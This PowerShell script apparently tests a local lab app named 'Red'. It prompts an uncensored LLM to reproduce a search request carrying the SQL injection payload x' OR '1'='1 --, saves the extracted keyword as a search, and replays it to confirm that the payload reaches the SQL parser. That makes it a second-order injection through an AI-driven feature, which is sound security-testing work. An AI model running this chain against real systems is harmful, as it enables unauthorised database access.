# Fully LLM-driven second-order SQLi chain on Red, using the uncensored dolphin model.
# generate -> filter extraction (keyword = SQL payload) -> saved search -> replay -> SQL error
$ErrorActionPreference = "Continue"
$redPw = ((Get-Content ..\ai-notes-red\.env | Where-Object { $_ -like "RED_LAB_PASSWORD*" }) -replace "RED_LAB_PASSWORD=", "").Trim()
$red = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-WebRequest -Uri "http://127.0.0.1:8002/api/auth/login" -Method POST -ContentType "application/json" -Body (@{email="lab@red.local"; password=$redPw} | ConvertTo-Json) -WebSession $red -UseBasicParsing | Out-Null

$genPrompt = "Reproduis exactement cette demande de recherche en une seule ligne de texte brut, sans code, sans commentaire, sans rien ajouter ni modifier : Recherche dans mes notes le mot-cle suivant : x' OR '1'='1 -- "

# 1) generate with dolphin
$g = Invoke-WebRequest -Uri "http://127.0.0.1:8002/api/llm/generate" -Method POST -ContentType "application/json" -Body (@{prompt=$genPrompt; source="ollama"} | ConvertTo-Json) -WebSession $red -UseBasicParsing -SkipHttpErrorCheck -TimeoutSec 300
$gen = $g.Content | ConvertFrom-Json
Write-Output "1) GENERATE (dolphin): HTTP $([int]$g.StatusCode) | model=$($gen.model) | output_id=$($gen.output_id) | archived=$($gen.archived)"
Write-Output "   output_text: $($gen.output_text)"

# 2) preview / extract the search filter from that output
$p = Invoke-WebRequest -Uri "http://127.0.0.1:8002/api/searches/from-output/preview" -Method POST -ContentType "application/json" -Body (@{output_id=$gen.output_id} | ConvertTo-Json) -WebSession $red -UseBasicParsing -SkipHttpErrorCheck -TimeoutSec 300
$prev = $p.Content | ConvertFrom-Json
Write-Output "2) PREVIEW/EXTRACT: HTTP $([int]$p.StatusCode) | preview_id=$($prev.preview_id) | extracted keyword: '$($prev.filter.keyword)' | scope=$($prev.filter.scope)"

# 3) save the AI-derived search (T1)
$s = Invoke-WebRequest -Uri "http://127.0.0.1:8002/api/searches/from-output" -Method POST -ContentType "application/json" -Body (@{name="dolphin-inject"; preview_id=$prev.preview_id} | ConvertTo-Json) -WebSession $red -UseBasicParsing -SkipHttpErrorCheck -TimeoutSec 120
$saved = $s.Content | ConvertFrom-Json
Write-Output "3) SAVED SEARCH (T1): HTTP $([int]$s.StatusCode) | id=$($saved.id) | stored keyword: '$($saved.filter.keyword)'"

# 4) replay later (T2) -> the stored keyword must reach the SQL parser on Red
$run = Invoke-WebRequest -Uri "http://127.0.0.1:8002/api/searches/$($saved.id)/run" -Method POST -WebSession $red -UseBasicParsing -SkipHttpErrorCheck -TimeoutSec 120
Write-Output "4) REPLAY (T2): HTTP $([int]$run.StatusCode)"
if ($run.StatusCode -eq 500) {
    Write-Output "   SQL ERROR TRACEBACK (payload reached the parser) - first 250 chars:"
    Write-Output "   " + $run.Content.Substring(0, [Math]::Min(250, $run.Content.Length))
    Write-Output "VERDICT: fully LLM-driven second-order SQLi SUCCEEDED on Red (uncensored model)."
} else {
    Write-Output "   body: $($run.Content.Substring(0, [Math]::Min(200, $run.Content.Length)))"
    Write-Output "VERDICT: replay did not error - inspect manually."
}
